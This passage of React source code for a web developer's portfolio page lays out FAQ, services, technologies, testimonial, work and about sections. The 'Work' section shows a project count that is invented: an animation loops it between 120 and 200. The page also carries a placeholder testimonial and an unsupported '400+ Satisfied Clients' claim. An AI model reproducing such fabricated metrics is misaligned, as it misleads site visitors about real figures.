              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700,
              fontSize: "clamp(11px,1.05vw,13px)", letterSpacing: "0.04em",
              textTransform: "uppercase", background: "#eef2f6", color: "#02060a",
              borderRadius: 999, padding: "clamp(13px,1.3vw,18px) clamp(20px,2.2vw,30px)",
              border: 0, cursor: "pointer", transition: "opacity 0.2s",
            }}
              onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
              onMouseLeave={e => e.currentTarget.style.opacity = "1"}
            >Book a Call</button>
            <button type="button" onClick={() => onOpenContact("left")} aria-label="Book a call" style={{
              display: "inline-flex", alignItems: "center", justifyContent: "center",
              width: "clamp(42px,3.4vw,52px)", height: "clamp(42px,3.4vw,52px)",
              borderRadius: "50%", background: "#eef2f6", color: "#02060a", flexShrink: 0,
              transition: "opacity 0.2s",
            }}
              onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
              onMouseLeave={e => e.currentTarget.style.opacity = "1"}
            >
              <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.8">
                <path d="M19 12H5M11 6l-6 6 6 6" strokeLinecap="round" strokeLinejoin="round" />
              </svg>
            </button>
          </div>
        </div>

        {/* Right: heading + questions */}
        <div style={{ flex: "2 1 560px", minWidth: 300 }}>
          <h2 style={{
            margin: "0 0 clamp(36px,5vw,80px)",
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
            fontSize: "clamp(28px,3.8vw,58px)", lineHeight: 1.1,
            letterSpacing: "-0.01em", textTransform: "uppercase", color: "#eef2f6",
          }}>Frequently Asked Questions</h2>
          <p style={{
            margin: "-48px 0 clamp(36px,5vw,80px)",
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: "clamp(14px,1.2vw,17px)",
            lineHeight: 1.6, color: "rgba(255,255,255,0.6)",
          }}>Answers to the questions clients ask me most often.</p>
          <div>
            {FAQS.map((item, i) => (
              <FAQAccordion
                key={item.q}
                item={item}
                index={i}
                open={open === i}
                onToggle={() => setOpen(open === i ? null : i)}
              />
            ))}
          </div>
        </div>
      </div>
      <script type="application/ld+json">{JSON.stringify(FAQ_SCHEMA)}</script>
    </section>
  );
}

// â”€â”€â”€ CLOSING CTA â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// Big centred headline with the clip sitting inline after "LET'S MOVE".
function ClosingCta({ onOpenContact }) {
  const [ref, inView] = useInView();
  return (
    <section
      id="become-client"
      onClick={e => {
        if (e.target === e.currentTarget) window.location.href = "mailto:Aqibfahraz@gmail.com";
      }}
      style={{ padding: "clamp(70px,9vw,140px) clamp(20px,5vw,60px)", cursor: "pointer" }}
    >
      <div ref={ref} style={{
        textAlign: "center",
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        <h2 style={{
          margin: 0,
          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
          fontSize: "clamp(34px,6.4vw,96px)", lineHeight: 1.12,
          letterSpacing: "-0.02em", textTransform: "uppercase", color: "#eef2f6",
        }}>
          <span style={{
            display: "inline-flex", alignItems: "center", flexWrap: "wrap",
            justifyContent: "center", gap: "clamp(10px,1.4vw,24px)",
          }}>
            Let's Move
            <video
              src="/Contact.mp4"
              autoPlay loop muted playsInline
              style={{
                width: "clamp(96px,13vw,200px)", height: "clamp(56px,7.4vw,112px)",
                objectFit: "cover", display: "block", verticalAlign: "middle",
              }}
            />
          </span>
          <br />
          The World Together
        </h2>

        <div style={{
          display: "flex", alignItems: "center", justifyContent: "center", gap: 12,
          marginTop: "clamp(28px,4vw,56px)",
        }}>
          <button type="button" onClick={() => onOpenContact("right")} style={{
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700,
            fontSize: "clamp(13px,1.3vw,19px)", letterSpacing: "0.02em",
            textTransform: "uppercase", background: "#eef2f6", color: "#02060a",
            borderRadius: 999, padding: "clamp(16px,1.7vw,26px) clamp(28px,3vw,48px)",
            border: 0, cursor: "pointer", transition: "opacity 0.2s",
          }}
            onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
            onMouseLeave={e => e.currentTarget.style.opacity = "1"}
          >Become a Client</button>
          <button type="button" onClick={() => onOpenContact("right")} aria-label="Become a client" style={{
            display: "inline-flex", alignItems: "center", justifyContent: "center",
            width: "clamp(52px,4.6vw,74px)", height: "clamp(52px,4.6vw,74px)",
            borderRadius: "50%", background: "#eef2f6", color: "#02060a", flexShrink: 0,
            transition: "opacity 0.2s",
          }}
            onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
            onMouseLeave={e => e.currentTarget.style.opacity = "1"}
          >
            <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.6">
              <path d="M19 12H5M11 6l-6 6 6 6" strokeLinecap="round" strokeLinejoin="round" />
            </svg>
          </button>
        </div>
      </div>
    </section>
  );
}

// â”€â”€â”€ OUR TECHNOLOGIES â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// Three tiers, each a list of techs. `icon` is a path in /public â€” drop the
// brand logos in and fill it; until then each row shows a lettered placeholder.
const TECH_ICON = n => `/Tech%20SVG/${n}.svg`;
const TECH_TIERS = [
  {
    tier: "Single",
    items: [
      { name: "HTML", icon: TECH_ICON("html") },
      { name: "CSS", icon: TECH_ICON("css") },
      { name: "WordPress", icon: TECH_ICON("wordpress") },
      { name: "Shopify", icon: TECH_ICON("shopify") },
    ],
  },
  {
    tier: "Middle",
    items: [
      { name: "Laravel", icon: TECH_ICON("laravel") },
      { name: "mySQL", icon: TECH_ICON("mysql") },
      { name: "vue", icon: TECH_ICON("vue") },
      { name: "PHP", icon: TECH_ICON("php") },
    ],
  },
  {
    tier: "Enterprise",
    items: [
      { name: "React.js", icon: TECH_ICON("react") },
      { name: "Azure", icon: TECH_ICON("azure") },
      { name: "Python", icon: TECH_ICON("python") },
      { name: "Angular", icon: TECH_ICON("angular") },
      { name: "Node.js", icon: TECH_ICON("nodejs") },
    ],
  },
];

function OurTechnologies() {
  const [ref, inView] = useInView();
  return (
    <section id="our-technologies" style={{ padding: "clamp(60px,8vw,120px) clamp(20px,5vw,60px)" }}>
      <div ref={ref} style={{
        display: "flex", flexWrap: "wrap", gap: "clamp(32px,4vw,64px)",
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        {/* Left: heading at the top, copy + CTA pinned to the bottom */}
        <div style={{
          flex: "1 1 340px", minWidth: 280,
          display: "flex", flexDirection: "column", justifyContent: "space-between",
          gap: "clamp(40px,6vw,90px)",
        }}>
          <h2 style={{
            margin: 0,
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
            fontSize: "clamp(34px,4.6vw,66px)", lineHeight: 1.05,
            letterSpacing: "-0.01em", textTransform: "uppercase", color: "#eef2f6",
            }}>My<br />Technologies</h2>

          <div>
            <p style={{
              margin: "0 0 clamp(18px,2vw,28px)", maxWidth: 380,
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
              fontSize: "clamp(14px,1.3vw,18px)", lineHeight: 1.6,
              color: "rgba(255,255,255,0.6)",
            }}>A personalized approach to every project â€” for the best results.</p>
            <div style={{ display: "flex", alignItems: "center", gap: 12 }}>
              <a href="#our-technologies" style={{
                fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700,
                fontSize: "clamp(11px,1.1vw,13px)", letterSpacing: "0.04em",
                textTransform: "uppercase", background: "#eef2f6", color: "#02060a",
                borderRadius: 999, padding: "clamp(14px,1.4vw,20px) clamp(24px,2.4vw,34px)",
                textDecoration: "none", transition: "opacity 0.2s",
              }}
                onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
                onMouseLeave={e => e.currentTarget.style.opacity = "1"}
              >More Technologies</a>
              <a href="#our-technologies" aria-label="More technologies" style={{
                display: "inline-flex", alignItems: "center", justifyContent: "center",
                width: "clamp(44px,3.6vw,56px)", height: "clamp(44px,3.6vw,56px)",
                borderRadius: "50%", background: "#eef2f6", color: "#02060a", flexShrink: 0,
                transition: "opacity 0.2s",
              }}
                onMouseEnter={e => e.currentTarget.style.opacity = "0.85"}
                onMouseLeave={e => e.currentTarget.style.opacity = "1"}
              >
                <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.8">
                  <path d="M19 12H5M11 6l-6 6 6 6" strokeLinecap="round" strokeLinejoin="round" />
                </svg>
              </a>
            </div>
          </div>
        </div>

        {/* Right: the three tier columns */}
        <div style={{
          flex: "2 1 560px",
          display: "grid", gridTemplateColumns: "repeat(auto-fit,minmax(180px,1fr))",
          gap: "clamp(20px,2.5vw,44px)",
        }}>
          {TECH_TIERS.map(col => (
            <div key={col.tier}>
              <div style={{
                display: "flex", alignItems: "center", justifyContent: "space-between",
                gap: 12, marginBottom: "clamp(20px,2.4vw,36px)",
                fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
                fontSize: "clamp(17px,1.8vw,26px)", letterSpacing: "0.01em",
                textTransform: "uppercase", color: "#eef2f6",
              }}>
                {col.tier}
                <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor"
                  strokeWidth="1.3" style={{ flexShrink: 0 }}>
                  <path d="M6 6l12 12M18 8v10H8" strokeLinecap="round" strokeLinejoin="round" />
                </svg>
              </div>
              {col.items.map(it => (
                <div key={it.name} style={{
                  display: "flex", alignItems: "center", gap: "clamp(12px,1.2vw,18px)",
                  padding: "clamp(14px,1.5vw,22px) 0",
                  borderTop: "1px solid rgba(255,255,255,0.12)",
                }}>
                  {it.icon ? (
                    <img src={it.icon} alt="" style={{
                      width: "clamp(22px,2vw,30px)", height: "clamp(22px,2vw,30px)",
                      objectFit: "contain", flexShrink: 0,
                    }} />
                  ) : (
                    <span aria-hidden="true" style={{
                      width: "clamp(22px,2vw,30px)", height: "clamp(22px,2vw,30px)",
                      borderRadius: 6, border: "1px solid rgba(255,255,255,0.25)",
                      display: "flex", alignItems: "center", justifyContent: "center",
                      fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700,
                      fontSize: "clamp(10px,0.9vw,13px)", color: "rgba(255,255,255,0.6)",
                      flexShrink: 0,
                    }}>{it.name[0].toUpperCase()}</span>
                  )}
                  <span style={{
                    fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
                    fontSize: "clamp(14px,1.3vw,19px)", color: "#eef2f6",
                  }}>{it.name}</span>
                </div>
              ))}
            </div>
          ))}
        </div>
      </div>
    </section>
  );
}

// â”€â”€â”€ TESTIMONIAL â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// Author line is a placeholder on purpose â€” swap in a real client's name/role
// once you have one; don't attribute a quote to someone who didn't give it.
function Testimonial() {
  const [ref, inView] = useInView();
  return (
    <section id="testimonial" style={{ padding: "clamp(60px,8vw,120px) clamp(20px,5vw,60px)" }}>
      <div ref={ref} style={{
        display: "flex", flexWrap: "wrap", gap: "clamp(32px,5vw,80px)",
        alignItems: "flex-start",
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        <img src="/project-power.webp" alt="UAM Power website" style={{
          flex: "1 1 420px", maxWidth: "min(100%, 800px)",
          height: "clamp(240px,32vw,490px)", objectFit: "cover", display: "block",
        }} />

        <div style={{ flex: "1 1 380px", minWidth: 280 }}>
          <div style={{
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 800,
            fontSize: "clamp(40px,4.5vw,64px)", lineHeight: 0.7,
            color: "#e8342a", marginBottom: "clamp(16px,2vw,28px)",
          }} aria-hidden="true">&ldquo;</div>

          <p style={{
            margin: 0,
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
            fontSize: "clamp(15px,1.5vw,21px)", lineHeight: 1.6,
            color: "#eef2f6",
          }}>
            We delivered an exceptional website representing the client's business
            and services. The site was user-friendly, visually appealing, and
            well-planned. The team's responsibility and cooperation in meeting all
            requirements with precision were remarkable...
          </p>

          <div style={{
            display: "flex", alignItems: "center", gap: "clamp(12px,1.4vw,20px)",
            marginTop: "clamp(18px,2vw,30px)",
            fontFamily: "'Plus Jakarta Sans',sans-serif",
            fontSize: "clamp(13px,1.2vw,17px)",
          }}>
            <span style={{ fontWeight: 700, color: "#eef2f6" }}>Client Name</span>
            <span style={{ width: 1, height: 20, background: "rgba(255,255,255,0.3)" }} />
            <span style={{ fontWeight: 400, color: "rgba(255,255,255,0.75)" }}>Role, Company</span>
          </div>

          <div style={{ marginTop: "clamp(40px,5vw,80px)" }}>
            <div style={{
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
              fontSize: "clamp(56px,7vw,104px)", lineHeight: 1,
              letterSpacing: "-0.02em", color: "rgba(255,255,255,0.45)",
            }}>400+</div>
            <div style={{
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 500,
              fontSize: "clamp(18px,2vw,30px)", letterSpacing: "0.01em",
              textTransform: "uppercase", color: "#eef2f6", marginTop: 8,
            }}>Satisfied Clients</div>
          </div>
        </div>
      </div>
    </section>
  );
}

function Services({ isMobile }) {
  const [ref, inView] = useInView();
  const [openService, setOpenService] = useState(null);

  return (
    <section id="services" style={{
      padding: "0 clamp(20px,5vw,60px) clamp(70px,10vw,140px)",
      scrollMarginTop: "clamp(100px,12vw,150px)",
    }}>
      <div ref={ref} style={{
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        {/* Big heading, like the reference */}
        <h2 style={{
          margin: 0,
          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
          fontSize: "clamp(40px,7vw,110px)", lineHeight: 1,
          letterSpacing: "-0.01em", textTransform: "uppercase", color: "#eef2f6",
        }}>Services</h2>
        <div style={{ marginTop: "clamp(32px,5vw,64px)" }}>
          {SERVICES_LIST.map(s => (
            <ServiceRow
              key={s.id}
              s={s}
              open={openService === s.id}
              onToggle={() => setOpenService(openService === s.id ? null : s.id)}
            />
          ))}
        </div>
      </div>
    </section>
  );
}

function Work({ isMobile }) {
  const [ref, inView] = useInView();

  // Ticks up one per half-second: starts at 120, and every time it hits 200 it
  // restarts from 140. Only runs while the section is on screen.
  const [count, setCount] = useState(120);
  useEffect(() => {
    if (!inView) return;
    const id = setInterval(() => setCount(c => (c >= 200 ? 140 : c + 1)), 1000);
    return () => clearInterval(id);
  }, [inView]);

  return (
    <section id="work" style={{ padding: "clamp(28px,10vw,140px) clamp(20px,5vw,60px) 0" }}>
      <div ref={ref} style={{
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        {/* Intro sentence with the CTA sitting inline inside the line */}
        <div style={{
          display: "flex", alignItems: "center", flexWrap: "wrap",
          gap: "clamp(10px,1.2vw,18px)",
          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
          fontSize: "clamp(20px,3vw,44px)", letterSpacing: "-0.02em",
          color: "rgba(255,255,255,0.45)",
        }}>
          <span>All my projects</span>
          <a href="#become-client" style={{
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 600,
            fontSize: "clamp(11px,1.1vw,15px)", letterSpacing: "0.02em",
            textTransform: "uppercase", color: "#eef2f6",
            background: "rgba(255,255,255,0.12)", borderRadius: 999,
            padding: "clamp(10px,1vw,16px) clamp(18px,1.8vw,30px)",
            textDecoration: "none", whiteSpace: "nowrap",
            transition: "background 0.25s ease",
          }}
            onMouseEnter={e => e.currentTarget.style.background = "rgba(255,255,255,0.2)"}
            onMouseLeave={e => e.currentTarget.style.background = "rgba(255,255,255,0.12)"}
          >Create New</a>
          <a href="#become-client" aria-label="Start a project" style={{
            display: "inline-flex", alignItems: "center", justifyContent: "center",
            width: "clamp(38px,3.4vw,58px)", height: "clamp(38px,3.4vw,58px)",
            borderRadius: "50%", background: "rgba(255,255,255,0.12)",
            color: "#eef2f6", flexShrink: 0, transition: "background 0.25s ease",
          }}
            onMouseEnter={e => e.currentTarget.style.background = "rgba(255,255,255,0.2)"}
            onMouseLeave={e => e.currentTarget.style.background = "rgba(255,255,255,0.12)"}
          >
            <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.8">
              <path d="M19 12H5M11 6l-6 6 6 6" strokeLinecap="round" strokeLinejoin="round" />
            </svg>
          </a>
          <span>are delivered with quality.</span>
        </div>

        {/* Big heading with the brand card sitting inline between the words */}
        <h2 id="work-proud" style={{
          display: "flex", alignItems: "center", flexWrap: "wrap",
          gap: "clamp(12px,1.6vw,28px)", margin: "clamp(28px,4vw,56px) 0 0",
          scrollMarginTop: "clamp(100px,12vw,150px)",
          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 800,
          fontSize: "clamp(34px,6vw,76px)", lineHeight: 0.94,
          letterSpacing: "-0.035em", textTransform: "uppercase", color: "#eef2f6",
        }}>
          <span>I Am</span>
          <span style={{
            display: "inline-flex", flexDirection: "column", justifyContent: "center",
            background: "#eef2f6", color: "#02060a",
            width: "clamp(96px,11vw,150px)", height: "clamp(58px,6.4vw,88px)",
            fontFamily: "'Plus Jakarta Sans',sans-serif", lineHeight: 1,
            textTransform: "none", flexShrink: 0,
          }}>
            <span style={{
              fontWeight: 800, fontSize: "clamp(16px,1.8vw,24px)",
              letterSpacing: "-0.02em", textAlign: "center",
            }}>Aqib Faraz</span>
          </span>
          <span>Proud</span>
        </h2>

        {/* Masonry: 3 columns, each card as tall as its own cover image, so the
            columns stagger naturally. 6 projects â†’ 3 on top, 3 below. */}
        <div style={{
          marginTop: "clamp(36px,6vw,72px)",
          columnCount: isMobile ? 1 : 3,
          columnGap: "clamp(8px,1vw,14px)",
        }}>
          {PROJECTS.map((p, i) => <WorkCard key={p.id} p={p} i={i} inView={inView} />)}
        </div>

        {/* More-projects strip: count on the left, CTA + thumbnails on the right */}
        <div style={{
          marginTop: "clamp(52px,6.5vw,96px)",
          paddingTop: "clamp(32px,4vw,60px)",
          paddingBottom: "clamp(20px,3vw,40px)",
          borderTop: "1px solid rgba(255,255,255,0.14)",
          display: "flex", alignItems: "flex-start", justifyContent: "space-between",
          flexWrap: "wrap", gap: "clamp(24px,3vw,48px)",
        }}>
          <div style={{
            fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
            fontSize: "clamp(34px,4.4vw,62px)", letterSpacing: "0.01em",
            color: "#eef2f6",
          }}>({count})</div>

          <div>
            <a href="#work" style={{
              display: "flex", alignItems: "center", gap: "clamp(10px,1.4vw,22px)",
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
              fontSize: "clamp(34px,4.4vw,62px)", letterSpacing: "-0.01em",
              textTransform: "uppercase", color: "#eef2f6", textDecoration: "none",
              transition: "opacity 0.25s ease",
            }}
              onMouseEnter={e => e.currentTarget.style.opacity = "0.6"}
              onMouseLeave={e => e.currentTarget.style.opacity = "1"}
            >
              More Projects
              <svg width="46" height="24" viewBox="0 0 46 24" fill="none" stroke="currentColor" strokeWidth="1.6" style={{ flexShrink: 0 }}>
                <path d="M45 12H2M13 3 2 12l11 9" strokeLinecap="round" strokeLinejoin="round" />
              </svg>
            </a>
            {/* Thumbnails slide left forever, clipped to this strip. The list is
                duplicated so the -50% loop point is seamless. */}
            <div style={{
              marginTop: "clamp(12px,1.4vw,20px)",
              width: "clamp(340px,40vw,600px)",
              overflow: "hidden",
            }}>
              <div style={{
                display: "flex", gap: 4, width: "max-content",
                animation: "marqueeLeft 22s linear infinite",
              }}>
                {[...PROJECTS, ...PROJECTS].map((p, idx) => (
                  <img key={idx} src={p.image} alt={p.title} style={{
                    width: "clamp(90px,11vw,152px)", height: "clamp(56px,7vw,96px)",
                    objectFit: "cover", display: "block", flexShrink: 0,
                  }} />
                ))}
              </div>
            </div>
          </div>
        </div>
      </div>
    </section>
  );
}

// â”€â”€â”€ STACK â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// â”€â”€â”€ TECHNOLOGIES â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// `menu.layout` is column-major: each column stacks its own
// blocks (a labelled bullet list, or a bare heading with no items) top to bottom.
function Technologies({ isMobile }) {
  const [ref, inView] = useInView();
  const menu = TECHNOLOGY_MENU;

  return (
    <section id="stack" style={{ padding: "clamp(70px,10vw,140px) clamp(20px,5vw,60px)" }}>
      <div ref={ref} style={{
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        <SectionLabel num="04" title="Technologies" />
        <div style={{
          marginTop: "clamp(36px,6vw,72px)",
          background: "#fff", borderRadius: 20, overflow: "hidden",
          display: "flex", flexWrap: "wrap",
        }}>
          {/* Sidebar */}
          <div style={{
            width: "clamp(240px,22vw,300px)", flexShrink: 0,
            padding: "clamp(32px,4vw,52px) clamp(28px,3vw,40px)",
            display: "flex", flexDirection: "column", justifyContent: "space-between", gap: 60,
            borderRight: isMobile ? "none" : "1px solid rgba(2,6,10,0.1)",
            borderBottom: isMobile ? "1px solid rgba(2,6,10,0.1)" : "none",
          }}>
            <div style={{
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 400,
              fontSize: "clamp(26px,3vw,34px)", letterSpacing: "0.02em",
              textTransform: "uppercase", color: "#02060a",
            }}>{menu.title}</div>
            <p style={{
              margin: 0, fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 15,
              lineHeight: 1.6, color: "rgba(2,6,10,0.6)", maxWidth: 220,
            }}>I develop online stores, CRM systems, SaaS platforms, and apps â€” integrating AI into processes and solutions.</p>
          </div>

          {/* Main technologies â€” column-major: each column stacks its own blocks */}
          <div style={{
            flex: 1, minWidth: 280, padding: "clamp(32px,4vw,52px) clamp(28px,3.5vw,48px)",
            display: "grid", gridTemplateColumns: "repeat(auto-fit,minmax(170px,1fr))",
            gap: "40px 32px", alignContent: "start",
          }}>
            {menu.layout.map((column, colI) => (
              <div key={colI} style={{ display: "flex", flexDirection: "column", gap: "clamp(32px,4vw,48px)" }}>
                {column.map((block, blockI) => (
                  <div key={blockI}>
                    {block.items.length > 0 ? (
                      <>
                        <div style={{
                          fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700, fontSize: 12,
                          letterSpacing: "0.08em", textTransform: "uppercase",
                          color: "rgba(2,6,10,0.4)", marginBottom: 16,
                        }}>{block.heading}</div>
                        <div style={{ display: "flex", flexDirection: "column", gap: 16 }}>
                          {block.items.map(it => (
                            <a key={it.label} href={it.href} style={{
                              display: "flex", alignItems: "flex-start", gap: 10,
                              fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 14,
                              fontWeight: 500, letterSpacing: "0.01em", textTransform: "uppercase",
                              color: "#02060a", textDecoration: "none", lineHeight: 1.35,
                              transition: "opacity 0.2s",
                            }}
                              onMouseEnter={e => e.currentTarget.style.opacity = "0.55"}
                              onMouseLeave={e => e.currentTarget.style.opacity = "1"}
                            >
                              <span style={{ width: 5, height: 5, borderRadius: "50%", marginTop: 6, border: "1px solid rgba(2,6,10,0.4)", flexShrink: 0 }} />
                              {it.label}
                            </a>
                          ))}
                        </div>
                        {block.pill && (
                          <span style={{
                            display: "inline-block", marginTop: 16,
                            fontFamily: "'Plus Jakarta Sans',sans-serif", fontSize: 12, fontWeight: 500,
                            color: "rgba(2,6,10,0.55)", background: "rgba(2,6,10,0.06)",
                            borderRadius: 999, padding: "6px 14px",
                          }}>{block.pill}</span>
                        )}
                      </>
                    ) : (
                      <a href="#stack" style={{
                        fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 800,
                        fontSize: "clamp(18px,2.2vw,25px)", letterSpacing: "-0.01em", textTransform: "uppercase",
                        color: "#02060a", textDecoration: "none", transition: "opacity 0.2s",
                      }}
                        onMouseEnter={e => e.currentTarget.style.opacity = "0.55"}
                        onMouseLeave={e => e.currentTarget.style.opacity = "1"}
                      >{block.heading}</a>
                    )}
                  </div>
                ))}
              </div>
            ))}
          </div>

          {/* Featured project panel â€” full column height via flex stretch */}
          <div style={{
            width: "clamp(240px,26vw,340px)", flexShrink: 0,
            background: "#333", padding: "clamp(28px,3.5vw,44px)",
            display: "flex", flexDirection: "column", gap: 20,
          }}>
            <div style={{
              fontFamily: "'Plus Jakarta Sans',sans-serif", fontWeight: 700, fontSize: 17,
              letterSpacing: "0.02em", textTransform: "uppercase", color: "#eef2f6",
            }}>New Project</div>
            <div style={{ flex: 1, minHeight: 260, borderRadius: 10, overflow: "hidden", background: "#1a1a1a" }}>
              <img src="/Coolag.png" alt="Latest project preview" style={{
                width: "100%", height: "100%", objectFit: "cover", display: "block",
              }} />
            </div>
          </div>
        </div>
      </div>
    </section>
  );
}

// â”€â”€â”€ ABOUT â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
function About() {
  const [ref, inView] = useInView();

  return (
    <section id="about" style={{
      padding: "clamp(70px,10vw,140px) clamp(20px,5vw,60px)",
      borderTop: "1px solid rgba(255,255,255,0.07)",
    }}>
      <div ref={ref} style={{
        opacity: inView ? 1 : 0, transform: inView ? "none" : "translateY(40px)",
        transition: "all 0.8s ease",
      }}>
        <SectionLabel num="05" title="About" />

        <div style={{
          marginTop: "clamp(36px,6vw,72px)",
          display: "grid",
          gridTemplateColumns: "repeat(auto-fit, minmax(280px, 1fr))",
          gap: "clamp(36px,6vw,80px)",
          alignItems: "start",
        }}>

          {/* LEFT: Photo + bio */}
          <div style={{ display: "flex", flexDirection: "column", gap: 32 }}>

            {/* Photo Card */}
            <div style={{ position: "relative", alignSelf: "center" }}>
              {/* Corner accents */}
              <div style={{
                position: "absolute", top: -8, left: -8, width: 28, height: 28,
                borderTop: "2px solid #f3f3f3", borderLeft: "2px solid #f3f3f3", zIndex: 2,
              }} />
              <div style={{
                position: "absolute", bottom: -8, right: -8, width: 28, height: 28,
                borderBottom: "2px solid #f3f3f3", borderRight: "2px solid #f3f3f3", zIndex: 2,
              }} />
              <div style={{
                position: "absolute", top: -8, right: -8, width: 28, height: 28,
                borderTop: "2px solid rgba(255,255,255,0.3)", borderRight: "2px solid rgba(255,255,255,0.3)", zIndex: 2,
              }} />
              <div style={{
                position: "absolute", bottom: -8, left: -8, width: 28, height: 28,
                borderBottom: "2px solid rgba(255,255,255,0.3)", borderLeft: "2px solid rgba(255,255,255,0.3)", zIndex: 2,
              }} />

              {/* Glow behind image */}
              <div style={{
                position: "absolute", inset: -1,
                background: "linear-gradient(135deg, rgba(255,255,255,0.08), transparent 60%)",
                zIndex: 0,
              }} />

              <img
                src={aqibPhoto}
                alt="Aqib Faraz"
                style={{
                  width: "clamp(200px,28vw,320px)",
                  height: "clamp(240px,34vw,380px)",
                  objectFit: "cover",
                  objectPosition: "top center",
                  display: "block",
                  position: "relative", zIndex: 1,
                  filter: "grayscale(20%) contrast(1.05)",
                  transition: "filter 0.4s ease",
                }}
                onMouseEnter={e => e.target.style.filter = "grayscale(0%) contrast(1.1)"}
                onMouseLeave={e => e.target.style.filter = "grayscale(20%) contrast(1.05)"}
              />

              {/* Status badge over image */}
              <div style={{
                position: "absolute", bottom: 16, left: 16, right: 16,
                background: "rgba(2,6,10,0.85)", backdropFilter: "blur(8px)",
                border: "1px solid rgba(255,255,255,0.2)",
                padding: "10px 14px", zIndex: 3,
                display: "flex", alignItems: "center", gap: 8,
              }}>
                <span style={{
                  width: 7, height: 7, borderRadius: "50%", background: "#f3f3f3",
                  boxShadow: "0 0 10px rgba(255,255,255,0.35)", display: "inline-block",
                  animation: "pulse 2s ease-in-out infinite", flexShrink: 0,
                }} />
                <span style={{
                  fontFamily: "'Space Mono',monospace", fontSize: 9,
                  letterSpacing: "0.2em", color: "#f3f3f3", textTransform: "uppercase",
